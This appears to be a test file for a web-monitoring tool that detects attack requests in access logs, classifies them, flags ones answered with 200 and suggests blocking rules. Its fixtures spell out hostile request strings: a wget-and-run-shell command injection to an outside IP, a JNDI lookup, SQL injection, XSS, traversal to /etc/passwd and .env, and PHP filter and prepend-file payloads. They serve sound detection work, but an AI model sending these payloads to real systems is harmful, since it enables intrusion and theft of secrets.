// Attacks in the access logs: what counts as one, the page's lists, and the two alerts (answered OK, one IP attacking).
// Run: npx tsx --test test/attacks.test.ts
import { test, after } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

process.env.DB_PATH = join(mkdtempSync(join(tmpdir(), "sm-attacks-")), "test.db");
const { migrate, run, q } = await import("../src/db/index.js");
const { parseAccessLine } = await import("../src/omn/tailer.js");
const { attackKind, AttackAcc, writeAttacks, attackView, alertAttacks } = await import("../src/omn/attacks.js");
const { webAttackFinding } = await import("../src/sec/findings.js");
const { loadRules } = await import("../src/alerts/engine.js");
migrate(() => undefined);
await loadRules();
after(() => setTimeout(() => process.exit(0), 50));

run("INSERT INTO servers(id, name, host, username, auth_type) VALUES (1, 'web-1', 'example.com', 'monitor', 'key')");
run("INSERT INTO log_sources(id, server_id, path, domains) VALUES (1, 1, '/var/log/apache2/site-access.log', '[\"maps.example.com\"]')");
const M = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
const p2 = (n: number) => String(n).padStart(2, "0");
const stamp = (ms: number) => { const d = new Date(ms); return `${p2(d.getUTCDate())}/${M[d.getUTCMonth()]}/${d.getUTCFullYear()}:${p2(d.getUTCHours())}:${p2(d.getUTCMinutes())}:${p2(d.getUTCSeconds())} +0000`; };
const line = (ip: string, ms: number, path: string, status: number, bytes = 420, ua = "Mozilla/5.0") =>
  parseAccessLine(`${ip} - - [${stamp(ms)}] "GET ${path} HTTP/1.1" ${status} ${bytes} "-" "${ua}" 3053464`)!;

test("what counts as an attack", () => {
  const yes: [string, string][] = [
    ["/.env", "secrets"], ["/secret/prod.env", "secrets"], ["/.env.production", "secrets"], ["/.git/config", "secrets"], ["/.svn/wc.db", "secrets"],
    ["/.aws/credentials", "secrets"], ["/.htaccess", "secrets"], ["/backup.zip", "secrets"], ["/db/dump.sql", "secrets"], ["/wp-config.php.bak", "secrets"],
    ["/phpinfo.php", "admin"], ["/phpinfo", "admin"], ["/wp-login.php", "admin"], ["/phpmyadmin/index.php", "admin"], ["/actuator/env", "admin"], ["/cgi-bin/luci", "admin"],
    ["/../../etc/passwd", "traversal"], ["/static/..%2f..%2f..%2fetc%2fpasswd", "traversal"], ["/x/%252e%252e%252fwin.ini", "traversal"],
    ["/(X(A))/:%E2%80%9D,1)%23If%20P=0%E2%80%A8r.Write(%E2%80%9CNEMESIIS-RCE:%E2%80%9D%26System.Environment.MachineName)/.../.../Windows/default.aspx/sss/..?\\..\\..?x", "traversal"],
    ["/search?q=1%20union%20select%20password%20from%20users", "injection"], ["/?x=${jndi:ldap://203.0.113.5/a}", "injection"], ["/p?name=<script>alert(1)</script>", "injection"],
    ["/index?cmd=;wget%20http://203.0.113.5/x.sh|sh", "injection"],
    // from a real flood
    ["/.env%00", "secrets"], ["/.env~", "secrets"], ["/.env.bak~", "secrets"], ["/.github/.env", "secrets"], ["/var/www/.aws/credentials", "secrets"], ["/.gitlab-ci.yml", "secrets"],
    ["/Jenkinsfile", "secrets"], ["/config/master.key", "secrets"], ["/api/v1/namespaces/default/secrets", "secrets"], ["/storage/logs/laravel.log", "secrets"],
    ["/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "admin"], ["/_profiler/phpinfo", "admin"],
    ["/..%c0%af..%c0%af..%c0%af.env", "traversal"], ["/..%5c..%5c..%5cwindows%5cwin.ini", "traversal"], ["/?file=../../../../var/www/html/.env", "traversal"],
    ["/?page=php://filter/convert.base64-encode/resource=wp-config.php", "injection"],
  ];
  for (const [u, k] of yes) assert.equal(attackKind(u), k, u);
  for (const u of ["/", "/gtfsroutes/api/trips/.ojp-92-1-I.1.TA.64.j26/stop-times", "/.well-known/acme-challenge/abc", "/.well-known/security.txt", "/assets/config.json",
    "/tiles/14/11000/7595.pbf", "/api/v1/orders?page=2", "/services/zone-a/offline/maps/main/tiles/1.pbf", "/gpstools/api/v1/environment/uv?lat=11.0&lon=77.0"])
    assert.equal(attackKind(u), null, u);
});

test("the page lists the IPs, paths and answers; an answer OK is flagged, the site's default page apart", async () => {
  const t0 = Math.floor(Date.now() / 3600000) * 3600000 - 3600000;
  const acc = new AttackAcc();
  acc.add(1, line("198.51.100.5", t0, "/shop/index.php", 200));              // the site serves PHP: .php is no attack here
  assert.equal(acc.add(1, line("198.51.100.6", t0 + 500, "/shop/missing.php", 404)), null);
  for (let k = 0; k < 40; k++) acc.add(1, line("192.0.2.10", t0 + k * 1000, k % 2 ? "/.env" : "/.git/config", 503, 420, "CensysInspect/1.1"));
  acc.add(1, line("192.0.2.11", t0 + 5000, "/.env", 404, 278));
  acc.add(1, line("192.0.2.12", t0 + 6000, "/backup.zip", 200, 52_428_800));    // served: something leaked
  // a single-page app answers every unknown path with its index page
  for (const p of ["/.git/HEAD", "/.aws/credentials", "/phpinfo"]) acc.add(1, line("192.0.2.13", t0 + 7000, p, 200, 1834));
  const hits = acc.take();
  assert.equal(acc.size, 0);
  writeAttacks(hits);
  await alertAttacks(hits, acc.recent(t0 + 30000));

  const v = attackView(t0 / 1000 - 60, t0 / 1000 + 3600);
  assert.equal(v.totals.requests, 40 + 1 + 1 + 3);
  assert.equal(v.totals.ips, 4);
  assert.equal(v.totals.ok, 1, "the backup only: the three same-size answers are the default page");
  assert.equal(v.ok[0].path, "/backup.zip");
  assert.equal(v.ok[0].defaultPage, false);
  assert.ok(v.ok.slice(1).every((o) => o.defaultPage));
  const top = v.ips[0];
  assert.deepEqual([top.ip, top.requests, top.paths, top.ua, top.sites], ["192.0.2.10", 40, 2, "CensysInspect/1.1", ["maps.example.com"]]);
  assert.deepEqual(top.codes, [[503, 40]]);
  assert.deepEqual(v.paths[0], { path: "/.env", kind: "secrets", requests: 21, ips: 2, codes: [[503, 20], [404, 1]], sites: ["maps.example.com"], servers: ["web-1"], last: v.paths[0].last, served: false });
  assert.equal(v.ips.find((x) => x.ip === "192.0.2.13")?.ok, 0, "the default page is not counted as answered");
  assert.ok(v.ips.find((x) => x.ip === "192.0.2.12")?.items.every((x) => x.served));
  assert.deepEqual(v.ok.map((o) => [o.path, o.why, o.sameAs]).sort(), [["/.aws/credentials", "catchall", 2], ["/.git/HEAD", "catchall", 2], ["/backup.zip", null, 0], ["/phpinfo", "catchall", 2]]);
  assert.deepEqual(v.sites.map((s) => [s.server, s.site, s.requests, s.ips, s.ok]), [["web-1", "maps.example.com", 45, 4, 1]]);
  assert.ok(v.from > 1e12 && v.ips[0].last > 1e12, "times in ms");

  const alerts = q<{ title: string; severity: string; category: string; fingerprint: string }>("SELECT title, severity, category, fingerprint FROM alerts ORDER BY id");
  assert.ok(alerts.some((a) => a.severity === "critical" && a.title.includes("/backup.zip answered 200")), JSON.stringify(alerts));
  assert.ok(alerts.some((a) => a.severity === "warning" && a.title === "web-1: 45 attack requests in a minute"), "a flood: ≥ 20 in a minute");
  assert.equal(alerts.length, 2);
  assert.ok(alerts.every((a) => a.category === "security"));
});

test("an attack in an ignored parameter answered with the page's normal content is no exposure", async () => {
  const t0 = Math.floor(Date.now() / 3600000) * 3600000 - 2 * 3600000;
  const acc = new AttackAcc();
  acc.add(1, line("198.51.100.9", t0, "/", 200, 10671));
  acc.add(1, line("192.0.2.40", t0 + 1000, "/?file=../../../../var/www/html/.env", 200, 10671));
  acc.add(1, line("192.0.2.40", t0 + 2000, "/download.php?file=../../.env", 200, 734));   // a real file read
  const inj = "/?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input";
  acc.add(1, line("192.0.2.41", t0 + 2500, inj, 200, 12_400));                          // injection, not the page's usual size
  const hits = acc.take();
  assert.deepEqual(hits.map((h) => [h.path, h.normal]), [["/?file=../../../../var/www/html/.env", true], ["/download.php?file=../../.env", false], [inj, false]]);
  writeAttacks(hits);
  const before = q("SELECT id FROM alerts").length;
  await alertAttacks(hits, acc.recent(t0 + 3000));
  const added = q<{ title: string }>("SELECT title FROM alerts ORDER BY id").slice(before).map((a) => a.title);
  assert.deepEqual(added, ["maps.example.com: /download.php?file=../../.env answered 200", `maps.example.com: ${inj.slice(0, 80)} answered 200`],
    "an injection is no exception: only the size shows nothing was served");
  // the reply, when the server's audit log keeps it
  run(`INSERT INTO attack_responses(server_id, uid, ts, ip, path, status, content_type, body, truncated) VALUES (1, 'u1', $1, '192.0.2.40', '/download.php?file=../../.env', 200, 'text/plain', 'DB_PASSWORD=***', 0)`, [t0 / 1000 + 2]);
  const v = attackView(t0 / 1000, t0 / 1000 + 3600);
  assert.equal(v.ok.find((o) => o.path.startsWith("/?file"))!.defaultPage, true);
  assert.equal(v.ok.find((o) => o.path === inj)!.why, null);
  assert.equal(v.totals.ok, 2);
  const leak = v.ok.find((o) => o.path.startsWith("/download"))!;
  assert.deepEqual([leak.response?.body, leak.response?.contentType, leak.response!.ts > 1e12], ["DB_PASSWORD=***", "text/plain", true]);
  assert.equal(v.ok.find((o) => o.path === inj)!.response, null);
});

test("AI insights: one security finding; the suggestion follows how the traffic arrives and never limits normal use", () => {
  const found: any[] = [];
  webAttackFinding(1, (t) => t, (f) => found.push(f), "cloudflare", false);
  assert.equal(found.length, 1);
  const f = found[0];
  assert.equal(f.key, "web-attacks");
  assert.equal(f.severity, "critical", "something was answered OK");
  const steps = f.detail.steps.join("\n");
  assert.match(f.detail.steps[0], /^First close what was answered/);
  assert.match(steps, /http.request.uri.path contains "\/.env"/);
  assert.match(steps, /\.\.\//);
  assert.ok(!/contains "\/\."\)/.test(steps), "never every dot-path");
  assert.match(steps, /block for 10 minutes/);
  assert.ok(!/fail2ban|1 hour/.test(JSON.stringify(f.detail.options) + steps), "nothing general");
  // reached directly: a Cloudflare rule would not see them, the server blocks them itself
  const direct: any[] = [];
  webAttackFinding(1, (t) => t, (x) => direct.push(x), "direct", false);
  assert.ok(!/Cloudflare/.test(direct[0].detail.steps.join("\n")));
  assert.match(direct[0].detail.options[0].option, /block them on this server/);
});

test("an attack sent on to the site's home page (a rewrite or redirect) is the default page, not an answer", () => {
  const t0 = Math.floor(Date.now() / 3600000) * 3600000 - 3 * 3600000;
  const acc = new AttackAcc();
  acc.add(2, line("198.51.100.9", t0, "/", 200, 18_250));
  acc.add(2, line("192.0.2.50", t0 + 1000, "/.env", 200, 18_310));          // the home page, a few bytes longer (a date in it)
  acc.add(2, line("192.0.2.50", t0 + 2000, "/.git/config", 200, 92));      // something else: may have served the file
  assert.deepEqual(acc.take().map((h) => [h.path, h.normal]), [["/.env", true], ["/.git/config", false]]);
});
